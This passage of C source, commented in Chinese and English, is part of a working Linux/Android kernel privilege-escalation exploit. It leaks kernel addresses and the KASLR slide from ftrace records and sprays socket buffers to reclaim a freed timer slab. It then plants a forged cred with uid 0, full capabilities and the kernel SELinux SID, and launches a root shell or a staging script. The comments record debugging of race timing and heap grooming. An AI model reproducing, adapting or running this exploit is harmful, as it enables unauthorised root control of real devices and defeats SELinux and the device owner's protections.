        return -1;
    }
    logf("[+] spray pool=%d sockets, %d per thread\n", g_pool_n,
         g_pool_n / SPRAY_THREADS);
    return 0;
}

/*
 * 把 per-cpu ring 的容量抬到 16384KB。
 *
 * 默认 buffer_size_kb 只有 1408 左右，而 burst 阶段要扫 8 个 CPU 各 32MB。
 * 扫描期间新记录会覆盖旧记录，目标页的 page_free 一旦被冲掉，就变成
 * 「burst missed」的假失败 —— 明明页已经回收了，只是记录没读到。
 *
 * 只在不小于当前值时上调，不主动调小；写失败也只是少一层保险，不影响流程。
 */
static void bump_trace_buffer(void)
{
    char b[32] = {0};
    int cur = -1;
    int fd = open(TR "/buffer_size_kb", O_RDONLY);

    if (fd >= 0)
    {
        if (read(fd, b, sizeof(b) - 1) > 0)
            cur = atoi(b);
        close(fd);
    }
    if (cur > 0 && cur < 16384)
    {
        char v[16];
        int after = -1;
        int fd2;

        snprintf(v, sizeof(v), "%d", 16384);
        wr(TR "/buffer_size_kb", v);
        fd2 = open(TR "/buffer_size_kb", O_RDONLY);
        if (fd2 >= 0)
        {
            char b2[32] = {0};

            if (read(fd2, b2, sizeof(b2) - 1) > 0)
                after = atoi(b2);
            close(fd2);
        }
        logf("[+] buffer_size_kb %d -> %d (requested 16384)\n", cur, after);
        return;
    }
    logf("[+] buffer_size_kb=%d\n", cur);
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * A page_alloc for the victim pfn is only a hit if one of our spray threads
 * performed it.  A system allocation can take the freed page first; reaping
 * that node would treat the system page contents as an rb_node and panic.
 */
static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;
        unsigned ord;

        /*
         * order 不能写死 1。
         *
         * 目标 8 KiB slab 被释放后，可能和相邻空闲页在 buddy 里合并成更高
         * order 的块，再以**块头 pfn** 被分配。只要块起点仍然是 victim 的
         * 8 KiB 基址（bp == pfn），payload 就能完整覆盖 victim slab，是有效
         * 命中。原来要求 order == 1，这类合并后的分配全部漏掉，表现就是
         * 页明明回收了却一直 burst missed / free_seen=0。
         *
         * order == 0 装不下 8 KiB payload，不算。
         */
        if (u64(b, i) != pfn)
            continue;
        ord = u32(b, i + 8);
        if (ord < 1 || ord > 10)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                return 1;
    }
    return 0;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    while (!atomic_load(&g_burst))
    {
        /* Failure paths join these threads without releasing them. */
        if (atomic_load(&g_stop_spray))
            return NULL;
        sched_yield();
    }
    /* Phase 1 runs before the target execs; it catches an early free. */
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    /* Phase 2 is released when the parent sees the victim page free. */
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE + SPRAY_POST)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    return NULL;
}

static void spray_join(pthread_t *th, const int *created)
{
    for (int i = 0; i < SPRAY_THREADS; i++)
        if (created[i])
            (void)pthread_join(th[i], NULL);
}

static void close_pipe(int p[2])
{
    for (int i = 0; i < 2; i++)
        if (p[i] >= 0)
        {
            close(p[i]);
            p[i] = -1;
        }
}

static void close_timer_go(void)
{
    if (g_timer_go_w >= 0)
    {
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int created[SPRAY_THREADS] = {0};
    int ready_p[2] = {-1, -1}, ack_p[2] = {-1, -1};
    int tid_p[2] = {-1, -1}, timer_go[2] = {-1, -1};
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed\n", tag);
        close_pipe(ready_p);
        close_pipe(ack_p);
        close_pipe(tid_p);
        close_pipe(timer_go);
        return;
    }
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        close_pipe(ready_p);
        close_pipe(ack_p);
        close_pipe(tid_p);
        close_pipe(timer_go);
        return;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    ready_p[1] = -1;
    close(ack_p[0]);
    ack_p[0] = -1;
    close(tid_p[1]);
    tid_p[1] = -1;
    close(timer_go[0]);
    timer_go[0] = -1;
    g_timer_go_w = timer_go[1];
    timer_go[1] = -1;
    char ch;
    int ready = read(ready_p[0], &ch, 1) == 1;
    close(ready_p[0]);
    ready_p[0] = -1;
    if (!ready)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        close_pipe(ack_p);
        close_pipe(tid_p);
        close_timer_go();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        res->retry = 1;
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    close(ack_p[1]);
    ack_p[1] = -1;
    int etid = 0;
    int got_tid = read(tid_p[0], &etid, sizeof(etid)) == sizeof(etid);
    close(tid_p[0]);
    tid_p[0] = -1;
    if (!got_tid)
        logf("[-] exec tid not received\n");

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        close_timer_go();
        res->retry = 1;
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = g_base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            close_timer_go();
            res->retry = 1;
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        close_timer_go();
        res->retry = 1;
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    /*
     * The victim slab must be ours end to end: a single foreign k_itimer in
     * the same 8 KiB page keeps it off the buddy list forever, so the burst
     * can never see it (free_seen=0).  Draw again instead of racing a page
     * that cannot free.
     */
    if (slab_own < (int)(0x2000 / TIMER_ALLOC))
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim slab shared (%d/%d own); retryable\n",
             tag, slab_own, (int)(0x2000 / TIMER_ALLOC));
        close_timer_go();
        res->retry = 1;
        return;
    }
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    /*
     * KASLR places the image inside a 4 GiB window, so the slide is the low
     * 32 bits of the call-site delta.  Vendor kernels may store call_site in
     * a 4-byte ftrace field (android15-8), leaving the high half garbage; a
     * result that is not 2 MiB aligned is unusable and must not feed the
     * static addresses embedded in the fake cred.
     */
    {
        unsigned long long slide = (site0 - STATIC_TIMER_SITE) & 0xffffffffULL;

        if (!(slide & 0x1fffffULL))
            g_slide = slide;
        else if (mode == 2)
        {
            /* The exec never ran, so the target can be reaped safely. */
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            close_timer_go();
            logf("[-] plant%d unusable slide=%#llx site0=%#llx; retryable\n",
                 tag, slide, site0);
            res->retry = 1;
            return;
        }
        else
            logf("[!] plant%d unusable slide=%#llx site0=%#llx (unused)\n",
                 tag, slide, site0);
    }

    {
        size_t off = (size_t)((V & 0x1fff) + 0x78);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            close_timer_go();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 3)
        {
            /*
             * probe：零写到自己这一页（page + 0x800），纯粹为了在 run_plant
             * 内部把 g_slide 算出来。写入目标不可达任何内核状态，
             * parent=0 也让 timerqueue 的 leftmost 归 NULL，完全无害。
             */
            unsigned long long page = V & ~0x1fffULL;

            build_payload(payload, off, 0, page + 0x800);
            logf("[+] plant%d probe off=%#zx (slide calibration)\n", tag, off);
        }
        else if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            unsigned long long *c = (unsigned long long *)(payload + off);
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            int fit = 0;

            if (off + CRED_REQ > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                close_timer_go();
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > 0x2000)
                    continue;
                if (b + 0x40 <= off || off + CRED_REQ <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                close_timer_go();
                res->retry = 1;
                return;
            }
            build_payload(payload, off, V + 0x78, target);
            /* rb_erase dirties uid/gid (c[1]) and leaves the erase target
             * in c[2]; the later zero plants repair both.  6.1's 4-byte
             * usage puts euid in c[2] as well, hence its own euid write. */
            c[3] = 0; /* euid/egid */
            c[4] = 0; /* fsuid/fsgid */
            if (CRED_UID_OFF == 8)
            {
                c[5] = 0; /* securebits */
                for (int i = 6; i <= 10; i++)
                    c[i] = FULLCAP; /* inh/prm/eff/bset/ambient */
            }
            else
            {
                for (int i = 5; i <= 9; i++)
                    c[i] = FULLCAP; /* inh/prm/eff/bset/ambient */
            }
            {
                size_t sec = CRED_UID_OFF == 8 ? 0x80 : 0x78;

                *(unsigned long long *)(payload + off + sec) =
                    page + blob; /* security */
                *(unsigned long long *)(payload + off + sec + 8) =
                    ROOT_USER_STATIC + g_slide;
                *(unsigned long long *)(payload + off + sec + 16) =
                    INIT_USER_NS_STATIC + g_slide;
                *(unsigned long long *)(payload + off + sec + 24) =
                    INIT_UCOUNTS_STATIC + g_slide;
                *(unsigned long long *)(payload + off + sec + 32) =
                    INIT_GROUPS_STATIC + g_slide;
            }
            /*
             * SELinux 的 cred blob 偏移来自 profile：0 表示它是唯一 blob，
             * 8 表示 landlock 在前面。
             *
             * 必须写满 4 个 sid 槽位 —— struct task_security_struct 是
             * { osid, sid, exec_sid, create_sid }，四个都是 u32：
             *   osid       换 cred 时的旧 sid
             *   sid        当前 sid，getenforce 之外的所有检查都看它
             *   exec_sid   execve 后要切换到的 sid
             *   create_sid 新建对象时的 sid
             *
             * 只写前两个的话，execve 之后进程会按 exec_sid（仍是原来的
             * shell 域）重新打标，等于白提权 —— 而且 enforce=1 时立刻被拦。
             * 参考实现就是一次写 4 个。
             */
            for (int i = 0; i < 4; i++)
                *(unsigned int *)(payload + blob + SELINUX_CRED_OFF + i * 4) =
                    SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred off=%#zx blob=%#zx sec=%#llx\n",
                 tag, off, blob, page + blob);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "recs=%d slab_own=%d/%d base=%#llx\n",
             tag, V, V + 0x78, pfn, slab_pfn, g_slide, nrec, slab_own,
             (int)(0x2000 / TIMER_ALLOC), g_base);
    }

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            if (pthread_create(&th[i], NULL, spray_thread, &args[i]) == 0)
                created[i] = 1;
        }
    }
    /*
     * Release the race without spray CPU contention; V is already captured,
     * so the burst can start immediately after the zombie appears.
     */
    logf("[+] plant%d spray armed, releasing target\n", tag);
    long go_ms = now_ms();
    if (g_timer_go_w >= 0)
    {
        ssize_t wn;
        int werr = 0;

        do
            wn = write(g_timer_go_w, "x", 1);
        while (wn < 0 && errno == EINTR);
        if (wn != 1)
            werr = errno;
        close_timer_go();
        if (wn != 1)
        {
            /* No go byte reached the target, so its exec never started and
             * no stale node exists.  Reap it and retry. */
            logf("[-] plant%d timer go failed errno=%d; retryable\n", tag, werr);
            atomic_store(&g_stop_spray, 1);
            atomic_store(&g_burst2, 1);
            spray_join(th, created);
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            free(payload);
            payload = NULL;
            res->retry = 1;
            return;
        }
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        spray_join(th, created);
        trace_stop();
        logf("[-] plant%d no zombie after %ldms; holding child\n", tag,
             now_ms() - go_ms);
        g_held++;
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d after %ldms\n",
         tag, T, etid, si.si_code, si.si_status, now_ms() - go_ms);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        spray_join(th, created);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        g_held++;
        return;
    }
    /*
     * 启动 phase 2 之前先把 ftrace 缓冲区读空。
     *
     * 每个 CPU 的 ring buffer 是持续累积的，phase 1 喷淋（数千次 socket
     * 分配）的记录都还在里面。不排空的话，下面第一轮 read 就会把这些**旧**
     * 记录读出来，而 scan_page_alloc_ours() 只判断「这个 pfn 有没有被某个
     * spray 线程分配过」，分不清是 phase 1 还是 phase 2 —— 于是立刻
     * hit=1 退出，看起来像 10ms 就命中。
     *
     * 实测后果：free_seen=0 却 hit=1，代码当成「页已回收到手」，接着去写
     * selinux_state，落点其实是别人的页，PANIC_ON_OOPS=y 上直接 panic。
     *
     * 排空只丢弃历史记录，不影响 phase 2 之后新产生的事件。
     */
    atomic_store(&g_burst, 1);
    /*
     * Phase 1 is already spraying.  When the victim page is freed, release
     * phase 2 immediately; detecting the free before the allocation would
     * otherwise leave the page to the next caller.
     */
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            /*
             * 先看释放、再看分配。
             *
             * 原来写成 if (alloc) hit=1; else if (free) free_seen=1; —— 同一批
             * 数据里 free 记录通常排在 alloc 之前，但因为 alloc 分支先判，
             * 只要命中了 alloc 就再也不会回来看 free，于是 free_seen 永远是
             * 0，后面那道「必须有 free_seen」的判据会把本来成功的一次也判成
             * 失败。顺序反过来就没有这个问题：先确认页确实被释放过，再确认
             * 它落到了我们的 spray 线程手里。
             */
            if (!free_seen && scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&g_burst2, 1);
            }
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
                hit = 1;
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    spray_join(th, created);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms "
         "victim_pfn=%#llx victim_V=%#llx\n",
         tag, free_seen, hit, now_ms() - t1, slab_pfn, V);
    if (!hit)
    {
        logf("[-] plant%d burst missed; holding zombie, retryable\n", tag);
        g_held++;
        res->retry = 1;
        free(payload);
        return;
    }
    /*
     * free_seen 只作为诊断信息，不作为成功的必要条件。
     *
     * 内核的 pcp（per-cpu page）快速释放路径**不发 mm_page_free 事件**，
     * 批量释放走的是 mm_page_free_batched。这两种情况下每个 pfn 都只有
     * alloc 记录、没有 free 记录 —— 要求 free_seen 会让本来成功的 plant
     * 全部判失败，永远卡在重试。
     *
     * 真正的判据是 scan_page_alloc_ours()：分配这个 pfn 的 pid 必须是我们
     * 自己的 spray 线程。这一条足以排除「系统别的路径抢到该页」的情况，
     * 因为那种分配的 pid 不在 g_spray_tids 里。
     */
    if (!free_seen)
    {
        logf("[!] plant%d hit without free_seen (pcp free emits no "
             "mm_page_free; alloc pid is ours, accepting)\n", tag);
    }

    usleep(1000);
    int st = 0;
    waitpid(T, &st, 0);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = V + 0x78;
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : "zero", target);
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = shell_mode ? "shell" : (g_fake_stage ? "fake" : "verify");
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode, NULL};
                char *const ep[] = {(char *)"PATH=/system/bin:/system/xbin", NULL};

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
        }
        if (R && (!g_fake_stage || task))
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

static int wait_child_main(const char *mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);
    if (rep.uid != 0)
    {
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child uid is not 0: cred write did not land\n");
        _exit(3);
    }

    if (!strcmp(mode, "fake"))
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        int st = 0;
        pid_t w;

        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[fake] child uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        w = fork();
        if (w == 0)
        {
            char *const av[] = {(char *)"sh",
                                (char *)"/data/local/tmp/ksu_stage.sh", NULL};

            execve("/system/bin/sh", av, envp);
            _exit(127);
        }
        if (w > 0)
            waitpid(w, &st, 0);
        logf("[fake] worker exit=%#x\n", st);
        _exit(0);
    }

    /*
     * Plant 1 zeroes uid+gid only; egid is still 2000.  If it stays that way
     * across execve(), cap_bprm's setgid downgrade intersects permitted with
     * the old (empty) set and the expanded bset never becomes effective.
     */
    errno = 0;
    {
        long sg = syscall(SYS_setresgid, 0, 0, 0);

        logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
    }
    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0)
    {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            char *const av[] = {(char *)"sh", (char *)"-i", NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

/* The fake payload writes fixed-width uid/euid pairs and a five-entry
 * capability block, so only the two cred layouts the profiles ship are safe
 * to synthesize. */
static int fake_layout_supported(void)
{
    if (CRED_UID_OFF == 4)
        return CRED_REQ == 0xb0 && CRED_ALLOC == 0xc0;
    if (CRED_UID_OFF == 8)
        return CRED_REQ == 0xb8 && CRED_ALLOC == 0xc0;
    return 0;
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0;
    char release[128] = {0};

    setvbuf(stdout, NULL, _IONBF, 0);
    /* A helper pipe can lose its reader when the system kills a target. */
    signal(SIGPIPE, SIG_IGN);

    g_kbuild = kbuild_current(release, sizeof(release));
    if (!g_kbuild)
    {
        logf("[-] unsupported kernel: %s\n",
             release[0] ? release : "(uname failed)");
        logf("[-] known builds:\n");
        kbuild_print_supported(stdout);
        return 1;
    }
    if (argc > 1 && !strcmp(argv[1], "build"))
    {
        logf("[+] running kernel: %s\n", release);
        kbuild_dump(g_kbuild, stdout);
        return 0;
    }
    logf("[+] build %s\n", release);

    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 ? argv[2] : "verify");

    if (argc > 1 && !strcmp(argv[1], "shell"))
        shell_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    if (argc > 1 && !strcmp(argv[1], "ids"))
        ids_only = 1;
    if (argc > 1 && !strcmp(argv[1], "fake"))
        g_fake_stage = 1;
    if (g_fake_stage && !fake_layout_supported())
    {
        logf("[-] fake cred layout not supported: uid=%#x cred=%#llx/%#llx\n",
             CRED_UID_OFF, CRED_REQ, CRED_ALLOC);
        return 1;
    }

    raw = malloc(48u << 20);
    if (!raw)
        return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu"))
        g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    pin(g_cpu);
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    enable_events();
    kick_rss();
    usleep(50000);

    if (discover_page_types(raw) != 0)
        return 1;
    if (ids_only)
        return 0;

    g_base = calibrate_base(raw);
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    prefill_timers(PREFILL_TIMERS);

    if (g_fake_stage && write_ksu_script() != 0)
    {
        logf("[-] cannot write /data/local/tmp/ksu_stage.sh\n");
        return 1;
    }

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + CRED_UID_OFF);
    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (ensure_pool() != 0)
        return 1;
    bump_trace_buffer();
    ensure_raw();
    /*
     * 一次性抽干 per-cpu ring 的积压。
     *
     * 常驻 raw fd 从 open 到第一次 burst 之间没有任何消费者读过，首轮 plant
     * 一开始就落后于 ring；扫描期间（要读 8 个 CPU 各 32MB）新记录不断覆盖
     * 旧记录，目标页的 page_free 记录就可能被冲掉 —— 表现就是 free_seen=0。
     *
     * 必须在**所有 plant 之前**做这一次，而不是每次 plant 前做：plant 内部
     * 目标进程被 SIGKILL 后页释放马上发生，那时再排空会把这条 page_free
     * 记录一起丢掉，free_seen 永远为 0。
     *
     * 抽干后每个 fd 都停在实时位置，后续读到的才是新事件。
     */
    {
        unsigned char tmp[65536];

        for (int c = 0; c < 8; c++)
            while (read(g_rawfd[c], tmp, sizeof(tmp)) > 0)
                ;
    }

    if (!g_fake_stage)
    {
        struct plant_res r;
